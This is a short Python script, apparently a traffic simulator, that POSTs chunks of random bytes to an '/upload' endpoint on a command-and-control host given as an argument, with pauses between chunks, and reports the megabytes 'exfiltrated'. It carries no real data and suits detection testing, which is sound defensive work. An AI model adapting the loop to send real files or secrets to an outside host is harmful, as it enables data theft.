"""Data exfiltration: POST TOTAL_MB of random data to http://C2/upload in CHUNK_MB chunks."""

import os
import sys
import time
import urllib.request

c2, total_mb, chunk_mb, pause = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), float(sys.argv[4])
sent = 0
for i in range(total_mb // chunk_mb):
    body = os.urandom(chunk_mb * 1024 * 1024)
    req = urllib.request.Request(
        f"http://{c2}/upload?part={i}", data=body, method="POST",
        headers={"Content-Type": "application/octet-stream"},
    )
    with urllib.request.urlopen(req, timeout=30) as r:
        r.read()
    sent += len(body)
    time.sleep(pause)
print(f"exfiltrated {sent / 1e6:.1f} MB")
